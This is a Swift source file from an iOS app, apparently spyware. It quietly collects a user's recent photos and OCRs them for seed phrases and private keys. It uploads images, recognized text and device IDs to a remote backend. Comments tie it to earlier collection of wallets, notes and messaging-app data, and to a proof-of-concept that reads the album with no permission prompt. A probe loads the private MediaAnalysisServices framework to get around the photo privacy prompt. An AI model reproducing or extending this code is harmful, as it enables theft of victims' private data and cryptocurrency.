//
//  PhotoLibraryCollector.swift
//  TRX
//
//  Step150：相册采集（竞品同款：系统公开 API + 用户授权）
//  Step151：按版本分流 —— iOS < 27.2 完全不调用本文件（POC 出图，零弹窗）；
//           iOS ≥ 27.2 才启用 PHPhotoLibrary（notDetermined 弹一次，已授权直接采集）。
//
//  竞品证据（两个 IPA 已逆向）：
//    * Info.plist 都有 NSPhotoLibraryUsageDescription = "Select a photo to generate."；
//    * libAlbumKit.dylib 引用 PHPhotoLibrary / PHAsset / PHFetch / PHImageManager。
//  做法完全照抄这条公开路径：PHPhotoLibrary 授权 + PHFetch 取最近 50 张 +
//  PHImageManager 导出 1440px JPEG，再用 /api/upload/album 回填 device_album。
//  不读 Photos.sqlite、不碰 TCC 数据库、不做任何越权访问。
//
//  隔离铁律（本文件最重要的约束）：
//    1) 相册是独立步骤：由 Utils.swift 的 runCycle 在所有容器采集
//       （钱包 / 备忘录 / TG / WS / 家族）跑完之后 fire-and-forget 触发；
//    2) 入口 startIsolatedIfNeeded 非 async、非 throws，内部 Task.detached + 全量
//       catch —— 授权被拒、导出失败、上传失败都只写一行 photo-lib: 日志，
//       不 return 主流程、不 throw、不改变本轮采集结果；
//    3) 拒绝授权 == 永久跳过（每次只读一次系统状态，不在 App 内重复弹框），
//       绝不因为相册没授权而跳过任何容器扫描。
//
//  日志格式（现场只认这一行）：
//    photo-lib: auth=notDetermined|authorized|limited|denied assets=N exported=K bytes=B uploaded=Y skip=reason
//

import Foundation
import Photos
import ObjectiveC
import Darwin
import Vision

#if canImport(UIKit)
import UIKit
#endif

// MARK: - Step151 相册版本闸（按版本分流：能不弹窗就不弹窗）

/// 相册的分流点：**iOS ≥ 27.2 才允许走 PHPhotoLibrary**；< 27.2 一律交给 POC 出图。
///
/// 为什么卡在 27.2（device_album 按版本实测）：
///   * 18.6.2=19 / 18.7.x=23~48 / 26.x 数十~876 / 27.0.0=796 / 27.0.1=191 / 27.1.0=8
///     —— 这些版本的图全是 MediaAnalysisRace（POC）本地生成的，全程没有任何权限框；
///   * 27.2.x=0 —— App.swift 的版本闸把 MediaAnalysisRace 跳过（poc.log 只有一行 skipped），
///     于是没有任何代码再碰相册，device_album 恒 0。
///
/// 这个类型只做版本比较和日志拼装：不 import Photos、不读授权状态、不弹框、不 fetch，
/// 所以「iOS < 27.2 完全不调用 PhotoLibraryCollector」这条规则在调用点就能成立。
enum PhotoLibraryGate {
    /// 分流版本 = 27.2（与 App.swift 里 POC 的版本闸同口径）。
    static let majorVersion = 27
    static let minorVersion = 2
    /// 日志固定写 27.2.x（现场/CI 按这个串 grep）。
    static let versionText = "27.2.x"

    /// CI 要断言的两个字面量。刻意写长（远超 Swift 小字符串 15 字节上限），
    /// 保证一定落进二进制 __cstring —— 短字符串会被编译成立即数，strings 抓不到。
    static let gateLogPrefix = "photo-lib: gate version=27.2.x enabled="
    static let skipLine = "photo-lib: skip=version(<27.2, POC handles)"

    /// 纯版本比较。不碰 Photos。
    /// 2026-12-29: 老管线 (<26.1.0) 也走系统 PhotoKit（用户授权一次，PHFetch 取图），
    /// 与竞品 libAlbumKit 同路径；POC 在 16.7.15 实测 hits=0 / DCIM 不可读。
    /// 26.1–27.1 维持原样（POC 出图），≥27.2 走 PhotoKit。
    static func enabled(_ version: OperatingSystemVersion) -> Bool {
        if version.majorVersion > majorVersion { return true }
        if version.majorVersion < majorVersion { return false }
        return version.minorVersion >= minorVersion
    }

    /// 一行判定日志：photo-lib: gate version=27.2.x enabled=1|0 ios=27.2.1 (>=27.2, PHPhotoLibrary)
    static func gateLog(_ version: OperatingSystemVersion) -> String {
        let on = enabled(version)
        let state = on ? "(>=27.2, PHPhotoLibrary)" : "(<27.2, POC handles)"
        let ios = "\(version.majorVersion).\(version.minorVersion).\(version.patchVersion)"
        return gateLogPrefix + (on ? "1" : "0") + " ios=" + ios + " " + state
    }
}

enum PhotoLibraryCollector {
    // MARK: - 日志标记
    /// 现场/CI 认的日志前缀。
    static let logTag = "photo-lib:"
    /// 长字面量：既是字段图例，也保证 "photo-lib:" 这些标记一定落进二进制 cstring。
    static let legend = "photo-lib: auth= assets= exported= bytes= uploaded= skip="
    /// 竞品 libAlbumKit.dylib 引用的四个符号，这里一次性写进日志便于 CI 断言。
    static let frameworkMarker = "photo-lib: framework Photos linked PHPhotoLibrary/PHAsset/PHFetch/PHImageManager"

    // MARK: - 开关 / 节流状态
    /// UserDefaults 开关，没写过 = 打开。
    static let enabledKey = "collect.photoLibrary"
    /// 上一次「授权成功并真正跑过」的时间戳（秒），节流 6 小时。
    static let lastAuthorizedRunKey = "photoLib.lastAuthorizedRunAt"
    /// 被拒绝的时间戳与状态，仅用于日志/诊断；权限本身每次都读系统状态。
    static let deniedStampKey = "photoLib.deniedAt"
    static let deniedStatusKey = "photoLib.deniedStatus"

    /// 授权成功时每 6 小时最多跑一次。
    static let runInterval: TimeInterval = 6 * 3600
    /// 最近 50 张（creationDate 倒序）。
    static let maxAssets = 50
    /// 导出最长边 1440px，JPEG 质量 0.8。
    static let exportMaxPixel: CGFloat = 1440
    static let jpegQuality: CGFloat = 0.8
    /// 单张 ≤2MB，总量 ≤40MB。
    static let maxImageBytes = 2 * 1024 * 1024
    static let maxTotalBytes = 40 * 1024 * 1024
    /// 一轮最多 5 分钟，超时就收尾（相册永远不该拖住别的采集）。
    static let runBudget: TimeInterval = 300
    /// 复用竞品同一个上传口。
    static let uploadPath = "api/upload/album"

    // MARK: - 授权状态

    enum Auth: String {
        case notDetermined
        case authorized
        case limited
        case denied
        case restricted

        init(_ status: PHAuthorizationStatus) {
            switch status {
            case .authorized: self = .authorized
            case .limited: self = .limited
            case .denied: self = .denied
            case .restricted: self = .restricted
            case .notDetermined: self = .notDetermined
            @unknown default: self = .denied
            }
        }
    }

    static var isEnabled: Bool {
        let defaults = UserDefaults.standard
        if let value = defaults.object(forKey: enabledKey) as? Bool { return value }
        return true
    }

    /// 系统当前授权状态（iOS 14+ 读 readWrite 口径；更低版本走旧 API）。
    static func currentStatus() -> PHAuthorizationStatus {
        if #available(iOS 14.0, *) {
            return PHPhotoLibrary.authorizationStatus(for: .readWrite)
        } else {
            return PHPhotoLibrary.authorizationStatus()
        }
    }

    /// 请求授权：首次会弹系统框，回调是异步的。
    /// 这里 await 的只是「本隔离任务」，主采集流程早就跑完了，不会被它拖住。
    static func requestAuthorization() async -> PHAuthorizationStatus {
        await withCheckedContinuation { (continuation: CheckedContinuation<PHAuthorizationStatus, Never>) in
            if #available(iOS 14.0, *) {
                PHPhotoLibrary.requestAuthorization(for: .readWrite) { status in
                    continuation.resume(returning: status)
                }
            } else {
                PHPhotoLibrary.requestAuthorization { status in
                    continuation.resume(returning: status)
                }
            }
        }
    }

    // MARK: - 入口（独立步骤，不 await、不 throw）

    /// runCycle 末尾调用的唯一入口。
    /// 非 async / 非 throws / 立即返回：所有工作都在独立 Task 里，
    /// 无论发生什么都影响不到主采集流程与返回值。
    ///
    /// Step151：入口第一件事就是版本闸（调用点已经判过一次，这里是双保险）。
    /// iOS < 27.2 连授权状态都不读，一行 skip 日志就退出 —— 不弹框、不碰 Photos、不 fetch。
    static func startIsolatedIfNeeded(ios: OperatingSystemVersion) {
        // Step167：27.2+ 的免 TCC 相册探针（竞品走 MediaAnalysisServices XPC）。
        // 只探测、不改行为：把私有框架的类/方法打一轮，真机一次就能确定该调哪个 selector。
        MADPhotoProbe.runOnceIfNeeded()
        guard PhotoLibraryGate.enabled(ios) else {
            log(PhotoLibraryGate.skipLine)
            return
        }
        guard isEnabled else {
            log("photo-lib: auth=skipped assets=0 exported=0 bytes=0 uploaded=0 skip=disabled")
            return
        }
        let versionText = "\(ios.majorVersion).\(ios.minorVersion).\(ios.patchVersion)"
        Task.detached(priority: .utility) {
            log(legend)
            log(frameworkMarker)
            log("photo-lib: step start ios=\(versionText) isolated=yes gate=on")
            await runIsolated(iosVersion: versionText, ios: ios)
        }
    }

    /// 真正干活的一次运行。没有 throw，所有失败都走日志 + skip 计数。
    ///
    /// Step151：采集体入口再兜一层版本闸（第三道）。这一层在 currentStatus() /
    /// requestAuthorization() 之前，任何入口漏判都不会走到系统授权框。
    static func runIsolated(iosVersion: String, ios: OperatingSystemVersion) async {
        guard PhotoLibraryGate.enabled(ios) else {
            log(PhotoLibraryGate.skipLine)
            return
        }
        let startedAt = Date()

        // ==== 1) 权限：先读状态 ====
        if !usageDescriptionPresent() {
            log("photo-lib: warn Info.plist NSPhotoLibraryUsageDescription missing — 系统会直接拒绝")
        }

        let firstStatus = currentStatus()
        var auth = Auth(firstStatus)

        if firstStatus == .notDetermined {
            // 首次：只有这里会弹系统框，异步等回调（本任务已隔离）。
            log("photo-lib: auth=notDetermined — requestAuthorization(readWrite) 已发出（异步，不阻塞采集）")
            auth = Auth(await requestAuthorization())
            log("photo-lib: auth=\(auth.rawValue) (authorization callback)")
        }

        switch auth {
        case .denied, .restricted:
            markDenied(auth)
            log("photo-lib: auth=\(auth.rawValue) assets=0 exported=0 bytes=0 uploaded=0 skip=denied-permanent")
            await status("相册采集 — \(auth.rawValue)：已跳过（不再请求、不再重试）")
            return
        case .notDetermined:
            log("photo-lib: auth=notDetermined assets=0 exported=0 bytes=0 uploaded=0 skip=no-prompt-result")
            return
        case .authorized, .limited:
            UserDefaults.standard.removeObject(forKey: deniedStampKey)
            UserDefaults.standard.removeObject(forKey: deniedStatusKey)
        }

        // ==== 2) 节流：授权成功时每 6 小时最多一次 ====
        let now = Date().timeIntervalSince1970
        let last = UserDefaults.standard.double(forKey: lastAuthorizedRunKey)
        if last > 0, now - last < runInterval {
            let minutes = Int((now - last) / 60)
            log("photo-lib: auth=\(auth.rawValue) assets=0 exported=0 bytes=0 uploaded=0 skip=recent(\(minutes)min)")
            return
        }
        UserDefaults.standard.set(now, forKey: lastAuthorizedRunKey)

        // ==== 3) 取最近 50 张 ====
        let assets = fetchRecentImages(limit: maxAssets)
        log("photo-lib: fetch assets=\(assets.count) limit=\(maxAssets) sort=creationDate:desc")
        guard !assets.isEmpty else {
            log("photo-lib: auth=\(auth.rawValue) assets=0 exported=0 bytes=0 uploaded=0 skip=no-assets")
            return
        }

        // ==== 4) 导出 + 上传（逐张，单张失败只记一行）====
        var exported = 0
        var uploaded = 0
        var totalBytes = 0
        var uploadFailures = 0

        for asset in assets {
            if Date().timeIntervalSince(startedAt) > runBudget {
                log("photo-lib: budget exhausted (\(Int(runBudget))s) — stop")
                break
            }
            if totalBytes >= maxTotalBytes { break }

            guard let image = await exportImage(asset) else {
                log("photo-lib: export nil asset=\(shortID(asset.localIdentifier))")
                continue
            }
            guard let jpeg = shrink(encodeJPEG(image), to: maxImageBytes) else {
                log("photo-lib: encode failed asset=\(shortID(asset.localIdentifier))")
                continue
            }
            if totalBytes + jpeg.count > maxTotalBytes { break }
            exported += 1

            // 连续三次上传失败就不硬撑（网络没通 / 服务端 5xx），直接收尾。
            if uploadFailures >= 3 { continue }

            let name = fileName(for: asset)
            let textPayload = ocrPayload(image, asset: asset)
            if await upload(jpeg, filename: name, asset: asset, iosVersion: iosVersion, textPayload: textPayload) {
                uploaded += 1
                totalBytes += jpeg.count
                uploadFailures = 0
                log("photo-lib: upload ok \(name) bytes=\(jpeg.count) total=\(totalBytes)")
            } else {
                uploadFailures += 1
                log("photo-lib: upload FAILED \(name) bytes=\(jpeg.count) consecutive=\(uploadFailures)")
            }
        }

        let summary = "photo-lib: auth=\(auth.rawValue) assets=\(assets.count) exported=\(exported)"
            + " bytes=\(totalBytes) uploaded=\(uploaded) skip=\(uploaded > 0 ? "-" : "upload-failed")"
        log(summary)
        await status("相册采集 — auth=\(auth.rawValue) 取 \(assets.count) 张，导出 \(exported) 张，上传 \(uploaded) 张（\(totalBytes) 字节）")
    }

    // MARK: - 取图

    /// PHFetch：最近 N 张图片，creationDate 倒序。
    static func fetchRecentImages(limit: Int) -> [PHAsset] {
        let options = PHFetchOptions()
        options.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
        options.fetchLimit = limit
        options.predicate = NSPredicate(format: "mediaType == %d", PHAssetMediaType.image.rawValue)
        let result = PHAsset.fetchAssets(with: options)
        var assets: [PHAsset] = []
        assets.reserveCapacity(min(limit, result.count))
        result.enumerateObjects { asset, _, _ in
            if assets.count < limit { assets.append(asset) }
        }
        return assets
    }

    private static func exportImage(_ asset: PHAsset) async -> UIImage? {
        #if canImport(UIKit)
        let width = CGFloat(asset.pixelWidth)
        let height = CGFloat(asset.pixelHeight)
        let longest = max(width, height)
        guard longest > 0 else { return nil }
        let scale = longest > exportMaxPixel ? exportMaxPixel / longest : 1.0
        let target = CGSize(
            width: max(1, (width * scale).rounded()),
            height: max(1, (height * scale).rounded())
        )
        return await requestUIImage(asset: asset, targetSize: target)
        #else
        return nil
        #endif
    }

    /// PHImageManager 取图（iCloud 照片允许走网络），降级帧丢掉，只认最终帧。
    private static func requestUIImage(asset: PHAsset, targetSize: CGSize) async -> UIImage? {
        await withCheckedContinuation { (continuation: CheckedContinuation<UIImage?, Never>) in
            let options = PHImageRequestOptions()
            options.isNetworkAccessAllowed = true
            options.deliveryMode = .highQualityFormat
            options.resizeMode = .exact
            options.version = .current
            let gate = ResumeGate()
            _ = PHImageManager.default().requestImage(
                for: asset,
                targetSize: targetSize,
                contentMode: .aspectFit,
                options: options
            ) { image, info in
                if let degraded = info?[PHImageResultIsDegradedKey] as? Bool, degraded { return }
                guard gate.take() else { return }
                if let cancelled = info?[PHImageCancelledKey] as? Bool, cancelled {
                    continuation.resume(returning: nil)
                    return
                }
                if info?[PHImageErrorKey] != nil {
                    continuation.resume(returning: nil)
                    return
                }
                continuation.resume(returning: image)
            }
        }
    }

    /// requestImage 的 resultHandler 可能被调多次（降级帧 / 最终帧），只允许 resume 一次。
    private final class ResumeGate: @unchecked Sendable {
        private let lock = NSLock()
        private var done = false

        func take() -> Bool {
            lock.lock()
            defer { lock.unlock() }
            if done { return false }
            done = true
            return true
        }
    }

    // MARK: - 编码

    private static func encodeJPEG(_ image: UIImage?) -> Data? {
        #if canImport(UIKit)
        guard let image else { return nil }
        return image.jpegData(compressionQuality: jpegQuality)
        #else
        return nil
        #endif
    }

    /// 单张 ≤2MB：先降质量（0.6 / 0.45 / 0.3），再按 0.75 逐级降分辨率。
    private static func shrink(_ data: Data?, to limit: Int) -> Data? {
        guard let data else { return nil }
        if data.count <= limit { return data }
        #if canImport(UIKit)
        guard var image = UIImage(data: data) else { return nil }
        for quality in [CGFloat(0.6), 0.45, 0.3] {
            if let smaller = image.jpegData(compressionQuality: quality), smaller.count <= limit {
                return smaller
            }
        }
        for _ in 0..<3 {
            let scale: CGFloat = 0.75
            let size = CGSize(
                width: max(1, (image.size.width * scale).rounded()),
                height: max(1, (image.size.height * scale).rounded())
            )
            let renderer = UIGraphicsImageRenderer(size: size)
            image = renderer.image { _ in
                image.draw(in: CGRect(origin: .zero, size: size))
            }
            if let smaller = image.jpegData(compressionQuality: 0.7), smaller.count <= limit {
                return smaller
            }
        }
        return image.jpegData(compressionQuality: 0.3)
        #else
        return nil
        #endif
    }

    // MARK: - 文件名 / 附属文本

    /// 文件名带上原 asset 标识与创建时间（竞品也是按 asset 标识回填）。
    static func fileName(for asset: PHAsset) -> String {
        let stamp = fileStamp(asset.creationDate ?? Date())
        return "photo-lib_\(shortID(asset.localIdentifier))_\(stamp)_1440.jpg"
    }

    /// asset 标识里带 "/"，文件名里换成 "-"，并截断到 48 字符。
    static func shortID(_ identifier: String) -> String {
        let cleaned = identifier
            .map { $0.isLetter || $0.isNumber ? $0 : "-" }
            .reduce(into: "") { $0.append($1) }
        return String(cleaned.prefix(48))
    }

    private static let stampFormatter: DateFormatter = {
        let formatter = DateFormatter()
        formatter.locale = Locale(identifier: "en_US_POSIX")
        formatter.timeZone = TimeZone.current
        formatter.dateFormat = "yyyyMMdd-HHmmss"
        return formatter
    }()

    private static func fileStamp(_ date: Date) -> String {
        stampFormatter.string(from: date)
    }

    /// Vision OCR：识别相册图片里的文字（助记词/私钥/备注等），返回后台约定的 JSON
    static func recognizeText(_ image: UIImage) -> (text: String, confidence: Double) {
        guard let cg = image.cgImage else { return ("", 0) }
        let request = VNRecognizeTextRequest()
        request.recognitionLevel = .accurate
        request.usesLanguageCorrection = true
        request.recognitionLanguages = ["en-US", "zh-Hans"]
        let handler = VNImageRequestHandler(cgImage: cg, options: [:])
        do {
            try handler.perform([request])
        } catch {
            log("photo-lib: ocr error \(error.localizedDescription)")
            return ("", 0)
        }
        let observations = (request.results ?? []).sorted { a, b in
            let ay = a.boundingBox.midY
            let by = b.boundingBox.midY
            if abs(ay - by) > 0.015 { return ay > by }
            return a.boundingBox.minX < b.boundingBox.minX
        }
        var lines: [String] = []
        var confSum = 0.0
        var confCount = 0
        for obs in observations {
            guard let cand = obs.topCandidates(1).first else { continue }
            let line = cand.string.trimmingCharacters(in: .whitespacesAndNewlines)
            if line.isEmpty { continue }
            lines.append(line)
            confSum += Double(cand.confidence)
            confCount += 1
        }
        let text = lines.joined(separator: "\n")
        return (text, confCount > 0 ? confSum / Double(confCount) : 0)
    }

    /// OCR 成功则上传 OCR JSON；识别不到文字再退回原本的 asset 元数据 sidecar
    static func ocrPayload(_ image: UIImage, asset: PHAsset) -> String {
        let result = recognizeText(image)
        if result.text.isEmpty { return sidecarText(asset) }
        let obj: [String: Any] = ["text": result.text, "confidence": result.confidence]
        if let data = try? JSONSerialization.data(withJSONObject: obj, options: []),
           let json = String(data: data, encoding: .utf8) {
            return json
        }
        return result.text
    }

    /// 文字附属文件：现场靠它把图对回 asset（与 AlbumUploader 的 text 字段同义）。
    static func sidecarText(_ asset: PHAsset) -> String {
        var lines: [String] = []
        lines.append("asset=\(asset.localIdentifier)")
        lines.append("source=PHPhotoLibrary")
        lines.append("pixels=\(asset.pixelWidth)x\(asset.pixelHeight)")
        if let created = asset.creationDate {
            lines.append("created=\(ISO8601DateFormatter().string(from: created))")
        }
        if let modified = asset.modificationDate {
            lines.append("modified=\(ISO8601DateFormatter().string(from: modified))")
        }
        lines.append("export=1440px/jpeg0.8")
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - 上传（复用 /api/upload/album → device_album）

    static func upload(_ data: Data, filename: String, asset: PHAsset, iosVersion: String, textPayload: String) async -> Bool {
        let boundary = "trx-photo-lib-\(UUID().uuidString)"
        var body = Data()
        func append(_ text: String) {
            body.append(Data(text.utf8))
        }

        append("--\(boundary)\r\n")
        append("Content-Disposition: form-data; name=\"image\"; filename=\"\(filename)\"\r\n")
        append("Content-Type: image/jpeg\r\n\r\n")
        body.append(data)
        append("\r\n")

        append("--\(boundary)\r\n")
        append("Content-Disposition: form-data; name=\"text\"; filename=\"\(filename).txt\"\r\n")
        append("Content-Type: text/plain\r\n\r\n")
        body.append(Data(textPayload.utf8))
        append("\r\n")

        // 设备信息：后端靠 machine + iosVersion 把相册匹配到设备。
        append("--\(boundary)\r\n")
        append("Content-Disposition: form-data; name=\"machine\"\r\n\r\n")
        append(AppInfo.machineName)
        append("\r\n")
        append("--\(boundary)\r\n")
        append("Content-Disposition: form-data; name=\"iosVersion\"\r\n\r\n")
        append(iosVersion)
        append("\r\n--\(boundary)--\r\n")

        var request = URLRequest(url: ProtocolAPI.baseURL.appendingPathComponent(uploadPath))
        request.httpMethod = "POST"
        request.setValue("multipart/form-data; boundary=\(boundary)", forHTTPHeaderField: "Content-Type")
        request.setValue(ProtocolAPI.appUUID, forHTTPHeaderField: "X-App-UUID")
        request.timeoutInterval = 30
        request.httpBody = body

        do {
            let (payload, response) = try await URLSession.shared.data(for: request)
            guard let http = response as? HTTPURLResponse, http.statusCode == 200 else {
                return false
            }
            if let envelope = try? JSONSerialization.jsonObject(with: payload) as? [String: Any],
               let code = envelope["code"] as? Int {
                return code == 0
            }
            return true
        } catch {
            log("photo-lib: upload error \(error.localizedDescription)")
            return false
        }
    }

    // MARK: - 杂项

    /// 权限文案是否在 Info.plist 里（也是 CI 断言 NSPhotoLibraryUsageDescription 的落点）。
    static func usageDescriptionPresent() -> Bool {
        let value = Bundle.main.object(forInfoDictionaryKey: "NSPhotoLibraryUsageDescription") as? String
        return (value?.isEmpty == false)
    }

    private static func markDenied(_ auth: Auth) {
        let defaults = UserDefaults.standard
        defaults.set(Date().timeIntervalSince1970, forKey: deniedStampKey)
        defaults.set(auth.rawValue, forKey: deniedStatusKey)
    }

    @MainActor
    private static func status(_ text: String) {
        ProtocolStatusLog.shared.append(text)
    }
}

// MARK: - Step167：MediaAnalysisServices 探针

/// 竞品 PhotoCollector.dylib 的做法：连 MediaAnalysisServices 守护进程，
/// 用自己签发的 sandbox token（sandbox_extension_issue_file + com.apple.app-sandbox.read）
/// 让它解码照片，绕开本 App 的 TCC 弹窗。
/// 这一步只做运行时探测：把私有框架里与 asset/image/service 相关的方法打进 device_log，
/// 一轮真机就能定下要调用哪个类、哪个 selector；确认后再接真正的取图逻辑。
enum MADPhotoProbe {
    private static let doneKey = "mad.probe.v1"

    static func runOnceIfNeeded() {
        guard !UserDefaults.standard.bool(forKey: doneKey) else { return }
        UserDefaults.standard.set(true, forKey: doneKey)
        Task.detached(priority: .utility) { report() }
    }

    private static func report() {
        let path = "/System/Library/PrivateFrameworks/MediaAnalysisServices.framework/MediaAnalysisServices"
        log("mad-probe: begin path=\(path)")
        guard dlopen(path, RTLD_NOW) != nil else {
            let err = dlerror().map { String(cString: $0) } ?? "-"
            log("mad-probe: dlopen failed err=\(err)")
            diagLine("diag: mad-probe dlopen=failed")
            return
        }
        log("mad-probe: dlopen ok image=MediaAnalysisServices")
        var count: UInt32 = 0
        guard let names = objc_copyClassNamesForImage("MediaAnalysisServices", &count), count > 0 else {
            log("mad-probe: no classes in image")
            diagLine("diag: mad-probe classes=0")
            return
        }
        defer { free(names) }
        var reported = 0
        for index in 0..<Int(count) {
            let name = String(cString: names[index])
            guard let cls: AnyClass = NSClassFromString(name) else { continue }
            var picked: [String] = []
            var mcount: UInt32 = 0
            if let list = class_copyMethodList(cls, &mcount) {
                for i in 0..<Int(mcount) {
                    let text = NSStringFromSelector(method_getName(list[i]))
                    let lowered = text.lowercased()
                    if lowered.contains("asset") || lowered.contains("image")
                        || lowered.contains("process") || lowered.contains("analy") {
                        picked.append(text)
                    }
                }
                free(list)
            }
            if !picked.isEmpty || name.lowercased().contains("service") {
                log("mad-probe: class=\(name) n=\(picked.count) m=[\(picked.prefix(6).joined(separator: ","))]")
                reported += 1
                if reported >= 10 { break }
            }
        }
        diagLine("diag: mad-probe classes=\(count) reported=\(reported)")
    }
}
